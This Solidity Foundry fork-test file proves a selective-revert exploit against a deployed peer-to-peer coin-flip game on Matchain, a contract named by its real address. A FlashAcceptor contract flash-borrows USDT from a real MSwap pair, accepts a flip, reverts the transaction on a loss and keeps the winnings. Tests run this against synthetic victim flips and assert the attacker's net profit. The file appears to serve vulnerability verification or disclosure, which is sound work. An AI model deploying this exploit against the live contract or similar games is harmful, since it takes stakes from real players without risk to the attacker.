// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {Test} from "forge-std/Test.sol";
import {SelectiveAcceptor, ICoinFlipGame, IERC20Min} from "../src/SelectiveAcceptor.sol";

interface ICoinFlipFull is ICoinFlipGame {
    function owner() external view returns (address);
    function feeRecipient() external view returns (address);
    function feeBP() external view returns (uint256);
    function nextFlipId() external view returns (uint256);
    function activeFlipCount() external view returns (uint256);
    function createFlip(address token, uint256 amount) external payable;
    function cancelFlip(uint256 flipId) external;
    function MIN_NATIVE_STAKE() external view returns (uint256);
    function minERC20Stake(address token) external view returns (uint256);
    function approvedTokens(address token) external view returns (bool);
    function getActiveFlipIds() external view returns (uint256[] memory);
    function relayers(address a) external view returns (bool);
    function pendingWithdrawals(address user, address token) external view returns (uint256);
}

interface IUniswapV2PairMin {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256, uint256, address, bytes calldata) external;
}

contract MatchainFlashBorrower {
    address constant PAIR = 0xD79C8dCd2400c602CF1eC6a4371DEBEf1210C792; // USDT/WBNB pair, token1=USDT
    IERC20Min constant USDT = IERC20Min(0xB6dc6C8b71e88642cEAD3be1025565A9eE74d1C6);
    uint256 public borrowed;
    uint256 public repaid;
    bool public ok;

    function go(uint256 amount) external {
        borrowed = amount;
        IUniswapV2PairMin(PAIR).swap(0, amount, address(this), hex"01");
    }

    function uniswapV2Call(address, uint256 amount0, uint256 amount1, bytes calldata) external {
        require(msg.sender == PAIR, "only pair");
        require(amount0 == 0 && amount1 == borrowed, "amount");
        repaid = (borrowed * 1000 + 996) / 997;
        USDT.transfer(PAIR, repaid);
        ok = true;
    }
}

/// @notice Uses a flash swap of the exact stake from MSwap, accepts the flip, reverts on loss and
///         on win repays the flash swap and forwards the net profit to owner (zero own capital).
contract FlashAcceptor {
    ICoinFlipGame public constant GAME = ICoinFlipGame(0xb71348d7035bC86bbb82471d2963789863E64b60);
    IUniswapV2PairMin public constant PAIR = IUniswapV2PairMin(0xD79C8dCd2400c602CF1eC6a4371DEBEf1210C792);
    IERC20Min public constant USDT = IERC20Min(0xB6dc6C8b71e88642cEAD3be1025565A9eE74d1C6);
    address public immutable owner;

    error Lost();
    error OnlyPair();
    error BadLoan();
    error NotUSDT();

    constructor() {
        owner = msg.sender;
    }

    receive() external payable {}

    function attack(uint256 flipId) external {
        require(msg.sender == owner, "owner");
        ICoinFlipGame.Flip memory f = GAME.getFlip(flipId);
        require(f.tokenAddress == address(USDT), "token");
        require(!f.resolved && !f.cancelled && f.acceptor == address(0), "inactive");
        PAIR.swap(0, f.amount, address(this), abi.encode(flipId, f.amount));
    }

    function uniswapV2Call(address, uint256 amount0, uint256 amount1, bytes calldata data) external {
        if (msg.sender != address(PAIR)) revert OnlyPair();
        (uint256 flipId, uint256 borrow) = abi.decode(data, (uint256, uint256));
        if (amount0 != 0 || amount1 != borrow) revert BadLoan();
        USDT.approve(address(GAME), borrow);
        GAME.acceptFlip(flipId);
        if (GAME.getFlip(flipId).winner != address(this)) revert Lost();
        GAME.withdraw(address(USDT));
        uint256 repay = (borrow * 1000 + 996) / 997;
        uint256 bal = USDT.balanceOf(address(this));
        if (bal < repay) revert BadLoan();
        uint256 profit = bal - repay;
        USDT.transfer(address(PAIR), repay);
        USDT.transfer(owner, profit);
    }
}

contract P2PFlipForkVerificationTest is Test {
    ICoinFlipFull constant GAME = ICoinFlipFull(0xb71348d7035bC86bbb82471d2963789863E64b60);
    address constant USDT = 0xB6dc6C8b71e88642cEAD3be1025565A9eE74d1C6;
    address constant MAT = 0x44a83a012B926853DFc1BBE2ec5BEf37126067e8;
    address constant IMPL_V2 = 0x035B9134c1e561c8436d6C940423D9618514c43D;
    address constant IMPL_V1 = 0xc65fd5a0D9B2f20672fB01a2C21E0F628079bEF6;
    address constant OWNER = 0x8C5e70A65F6Ad1cAe7f9F242e43eE40116d5AF43;
    address constant VICTIM = address(0xBEEF01);
    address constant VICTIM2 = address(0xBEEF03);
    address constant HONEST = address(0xBEEF02);
    uint256 constant FRESH = 190099567;
    uint256 constant PIN = 189735117;
    bytes32 constant IMPL_SLOT = 0x360894a13BA1A3210667c828492Db98dcA3e2076cc3735a920a3ca505d382bbc;
    IUniswapV2PairMin constant USDT_WBNB_PAIR = IUniswapV2PairMin(0xD79C8dCd2400c602CF1eC6a4371DEBEf1210C792);
    IUniswapV2PairMin constant USDT_WETH_PAIR = IUniswapV2PairMin(0xBD4183F0Fb3D13622AccafcA66ebC95CD7A51a99);
    IUniswapV2PairMin constant USDT_USDC_PAIR = IUniswapV2PairMin(0x19fd009bE3c1F631E03edc009EDa4BbD58486C49);

    receive() external payable {}

    function setUp() public {
        require(block.chainid == 698, "not matchain");
        if (block.number != FRESH && block.number != PIN) revert("unexpected fork block");
    }

    function _fee(uint256 stake, uint256 feeBP) internal pure returns (uint256) {
        uint256 pool = stake * 2;
        return (pool / 10_000) * feeBP + ((pool % 10_000) * feeBP) / 10_000;
    }

    function _randomness(address acceptor) internal view returns (uint256) {
        return uint256(
            keccak256(abi.encodePacked(block.prevrandao, blockhash(block.number - 1), block.timestamp, acceptor))
        );
    }

    function _findContext(address acceptor, bool wantWin, uint256 start) internal returns (uint256 used) {
        for (uint256 i = start; i < start + 1000; i++) {
            vm.roll(block.number + 1);
            vm.warp(block.timestamp + 1);
            vm.prevrandao(bytes32(uint256(keccak256(abi.encode("prand", i)))));
            bool acceptorWins = (_randomness(acceptor) % 2 == 1);
            if (acceptorWins == wantWin) return i;
        }
        revert("no context found");
    }

    function test_liveStateFresh() public {
        require(block.number == FRESH, "fresh");
        assertEq(GAME.owner(), OWNER);
        assertEq(GAME.feeRecipient(), OWNER);
        assertEq(GAME.feeBP(), 50);
        assertEq(GAME.nextFlipId(), 460);
        assertEq(GAME.activeFlipCount(), 0);
        assertEq(GAME.MIN_NATIVE_STAKE(), 1e14);
        assertEq(GAME.minERC20Stake(USDT), 1e6);
        assertEq(GAME.minERC20Stake(MAT), 1e17);
        assertTrue(GAME.approvedTokens(USDT));
        assertTrue(GAME.approvedTokens(MAT));
        assertEq(OWNER.code.length, 0);
        assertEq(address(GAME).balance, 82593758515683156);
        assertEq(IERC20Min(USDT).balanceOf(address(GAME)), 11_020_000);
        assertEq(IERC20Min(MAT).balanceOf(address(GAME)), 10_349_434_777_777_776_999);
        assertEq(GAME.pendingWithdrawals(OWNER, address(0)), 776_748_792_578_415);
        assertEq(GAME.pendingWithdrawals(OWNER, USDT), 20_000);
        assertEq(GAME.pendingWithdrawals(OWNER, MAT), 532_176_777_777_776_999);
        bytes32 slot = vm.load(address(GAME), IMPL_SLOT);
        assertEq(address(uint160(uint256(slot))), IMPL_V2);
        assertEq(keccak256(address(GAME).code), 0x864cc9ad53b338b82da1f7cab85ab0b3d5c8861acb422b6fec63cf36234f36a6);
        assertEq(keccak256(IMPL_V2.code), 0xcdb4e00a657792a1cf835cd4a16836c56ee1b3c8a987541226e6cc0ae1fc5cbf);
        assertEq(keccak256(IMPL_V1.code), 0x2758ca3e4ba8c24b22ca1fb4fe0c841e16fbc38af41f18f508d22bf202ffb676);
        // Last historical flip 459 resolved, long before fresh block.
        ICoinFlipGame.Flip memory f459 = GAME.getFlip(459);
        assertTrue(f459.resolved);
        assertEq(f459.createdAt, 1751984249);
        uint256[] memory active = GAME.getActiveFlipIds();
        assertEq(active.length, 0);
        emit log_named_uint("fresh_block", block.number);
        emit log_named_uint("nextFlipId", GAME.nextFlipId());
        emit log_named_uint("activeFlipCount", GAME.activeFlipCount());
        emit log_named_uint("game_native", address(GAME).balance);
        emit log_named_uint("game_usdt", IERC20Min(USDT).balanceOf(address(GAME)));
    }

    function test_noActiveVictim() public {
        // Demo helper call against a resolved historical flip reverts; no live target exists.
        SelectiveAcceptor helper = new SelectiveAcceptor();
        vm.expectRevert(SelectiveAcceptor.Inactive.selector);
        helper.attackToken(459, MAT);
        assertEq(GAME.activeFlipCount(), 0);
        assertEq(GAME.nextFlipId(), 460);
    }

    function test_selectiveRevertNativeFresh() public {
        uint256 stake = 1 ether; // dossier unit; live synthetic victim in fork
        uint256 fee = _fee(stake, 50);
        uint256 payout = 2 * stake - fee;
        vm.deal(VICTIM, stake);
        vm.prank(VICTIM);
        GAME.createFlip{value: stake}(address(0), stake);
        uint256 flipId = GAME.nextFlipId() - 1;
        SelectiveAcceptor attacker = new SelectiveAcceptor();
        vm.deal(address(this), stake);

        _findContext(address(attacker), false, 1);
        uint256 g0 = gasleft();
        (bool okLoss, bytes memory ret) = address(attacker).call{value: stake}(
            abi.encodeCall(SelectiveAcceptor.attackNative, (flipId))
        );
        uint256 gasLoss = g0 - gasleft();
        assertFalse(okLoss);
        assertEq(bytes4(ret), SelectiveAcceptor.Lost.selector);
        ICoinFlipGame.Flip memory f1 = GAME.getFlip(flipId);
        assertFalse(f1.resolved);
        assertEq(f1.acceptor, address(0));
        assertEq(GAME.activeFlipCount(), 1);
        assertEq(address(this).balance, stake); // stake returned on revert
        assertEq(GAME.pendingWithdrawals(VICTIM, address(0)), 0);

        _findContext(address(attacker), true, 1001);
        uint256 g1 = gasleft();
        uint256 balBefore = address(this).balance;
        attacker.attackNative{value: stake}(flipId);
        uint256 gasWin = g1 - gasleft();
        ICoinFlipGame.Flip memory f2 = GAME.getFlip(flipId);
        assertTrue(f2.resolved);
        assertEq(f2.winner, address(attacker));
        assertEq(GAME.activeFlipCount(), 0);
        assertEq(address(attacker).balance, 0); // forwarded all to owner
        assertEq(address(this).balance - balBefore, stake - fee); // owner gets 2X-fee for spending X => net +X-fee
        emit log_named_uint("native_stake_wei", stake);
        emit log_named_uint("native_fee_wei", fee);
        emit log_named_uint("native_payout_wei", payout);
        emit log_named_uint("native_losing_gas", gasLoss);
        emit log_named_uint("native_winning_gas", gasWin);
        emit log_named_uint("native_gasprice_wei", tx.gasprice);
    }

    function test_selectiveRevertUSDTFresh() public {
        uint256 stake = 10_000_000; // 10 USDT
        uint256 fee = _fee(stake, 50);
        uint256 payout = 2 * stake - fee;
        deal(USDT, VICTIM, stake, true);
        vm.prank(VICTIM);
        IERC20Min(USDT).approve(address(GAME), stake);
        vm.prank(VICTIM);
        GAME.createFlip(USDT, stake);
        uint256 flipId = GAME.nextFlipId() - 1;
        SelectiveAcceptor attacker = new SelectiveAcceptor();
        deal(USDT, address(this), stake, true);
        IERC20Min(USDT).approve(address(attacker), stake);

        _findContext(address(attacker), false, 10_001);
        uint256 g0 = gasleft();
        (bool okLoss,) = address(attacker).call(abi.encodeCall(SelectiveAcceptor.attackToken, (flipId, USDT)));
        uint256 gasLoss = g0 - gasleft();
        assertFalse(okLoss);
        assertEq(IERC20Min(USDT).balanceOf(address(this)), stake); // transferFrom rolled back
        assertEq(GAME.activeFlipCount(), 1);

        _findContext(address(attacker), true, 50_001);
        uint256 g1 = gasleft();
        uint256 beforeBal = IERC20Min(USDT).balanceOf(address(this));
        attacker.attackToken(flipId, USDT);
        uint256 gasWin = g1 - gasleft();
        assertEq(GAME.getFlip(flipId).winner, address(attacker));
        assertEq(IERC20Min(USDT).balanceOf(address(this)) - beforeBal, stake - fee);
        assertEq(IERC20Min(USDT).balanceOf(address(attacker)), 0);
        emit log_named_uint("usdt_stake_units", stake);
        emit log_named_uint("usdt_fee_units", fee);
        emit log_named_uint("usdt_payout_units", payout);
        emit log_named_uint("usdt_losing_gas", gasLoss);
        emit log_named_uint("usdt_winning_gas", gasWin);
        emit log_named_uint("usdt_gasprice_wei", tx.gasprice);

        // Minimum 1 USDT flip as separate snapshot.
        uint256 snap = vm.snapshotState();
        uint256 s1 = 1_000_000;
        deal(USDT, VICTIM2, s1, true);
        vm.prank(VICTIM2);
        IERC20Min(USDT).approve(address(GAME), s1);
        vm.prank(VICTIM2);
        GAME.createFlip(USDT, s1);
        uint256 fid = GAME.nextFlipId() - 1;
        SelectiveAcceptor a2 = new SelectiveAcceptor();
        IERC20Min(USDT).approve(address(a2), s1);
        _findContext(address(a2), true, 80_001);
        a2.attackToken(fid, USDT);
        assertEq(GAME.getFlip(fid).winner, address(a2));
        // no balance assertion here since payout went to this test owner
        emit log_named_uint("usdt_min_stake", s1);
        emit log_named_uint("usdt_min_fee", _fee(s1, 50));
        vm.revertToState(snap);
    }

    function test_flashSwapLenderAndFlashAttackUSDT() public {
        // 1) Prove MSwap V2 USDT/WBNB pair can lend USDT via flash swap with 0.3% fee.
        (uint112 wbnbR, uint112 usdtR,) = USDT_WBNB_PAIR.getReserves();
        assertEq(uint256(wbnbR), 88407582387249420);
        assertEq(uint256(usdtR), 964544353);
        emit log_named_uint("mswap_usdt_reserve", uint256(usdtR));
        assertEq(USDT_WBNB_PAIR.token0(), 0x4200000000000000000000000000000000000006);
        assertEq(USDT_WBNB_PAIR.token1(), USDT);

        MatchainFlashBorrower fb = new MatchainFlashBorrower();
        deal(USDT, address(fb), 3020, true); // covers ceil(1e6*1000/997)-1e6 = 3010 units
        fb.go(1_000_000);
        assertTrue(fb.ok());
        assertEq(fb.repaid(), 1_003_010);
        emit log_named_uint("flash_borrow_usdt", fb.borrowed());
        emit log_named_uint("flash_repay_usdt", fb.repaid());

        // 2) End-to-end atomic flash swap + selective-revert attack on a synthetic 10 USDT victim flip.
        uint256 stake = 10_000_000;
        deal(USDT, VICTIM, stake, true);
        vm.prank(VICTIM);
        IERC20Min(USDT).approve(address(GAME), stake);
        vm.prank(VICTIM);
        GAME.createFlip(USDT, stake);
        uint256 flipId = GAME.nextFlipId() - 1;
        FlashAcceptor fa = new FlashAcceptor();
        uint256 repay = (stake * 1000 + 996) / 997;
        uint256 expectedProfit = 2 * stake - _fee(stake, 50) - repay;

        _findContext(address(fa), false, 120_001);
        (bool okLose,) = address(fa).call(abi.encodeCall(FlashAcceptor.attack, (flipId)));
        assertFalse(okLose);
        assertEq(GAME.activeFlipCount(), 1);

        _findContext(address(fa), true, 160_001);
        fa.attack(flipId);
        assertEq(GAME.getFlip(flipId).winner, address(fa));
        assertEq(IERC20Min(USDT).balanceOf(address(this)), expectedProfit);
        emit log_named_uint("flash_attack_stake", stake);
        emit log_named_uint("flash_repay", repay);
        emit log_named_uint("flash_attack_net_profit", expectedProfit);
        // At 1 USDT min stake the flash attack net is 987,000 units = 0.987 USDT before gas.
        uint256 payout1 = 2 * 1_000_000 - _fee(1_000_000, 50);
        uint256 repay1 = (uint256(1_000_000) * 1000 + 996) / 997;
        assertEq(payout1 - repay1, 986_990);
    }

    function test_cancelAndHonestResolutionAccounting() public {
        uint256 stake = 0.01 ether;
        vm.deal(VICTIM, stake);
        vm.prank(VICTIM);
        GAME.createFlip{value: stake}(address(0), stake);
        uint256 id = GAME.nextFlipId() - 1;
        vm.prank(VICTIM);
        GAME.cancelFlip(id);
        assertTrue(GAME.getFlip(id).resolved);
        assertTrue(GAME.getFlip(id).cancelled);
        assertEq(GAME.activeFlipCount(), 0);
        assertEq(GAME.pendingWithdrawals(VICTIM, address(0)), stake);
        vm.prank(VICTIM);
        GAME.withdraw(address(0));
        assertEq(VICTIM.balance, stake);

        uint256 s2 = 0.02 ether;
        vm.deal(VICTIM, s2);
        vm.deal(HONEST, s2);
        vm.prank(VICTIM);
        GAME.createFlip{value: s2}(address(0), s2);
        uint256 id2 = GAME.nextFlipId() - 1;
        uint256 fee2 = _fee(s2, 50);
        vm.prank(HONEST);
        GAME.acceptFlip{value: s2}(id2);
        address winner = GAME.getFlip(id2).winner;
        assertTrue(winner == VICTIM || winner == HONEST);
        uint256 wPend = GAME.pendingWithdrawals(winner, address(0));
        assertEq(wPend, 2 * s2 - fee2);
    }
}
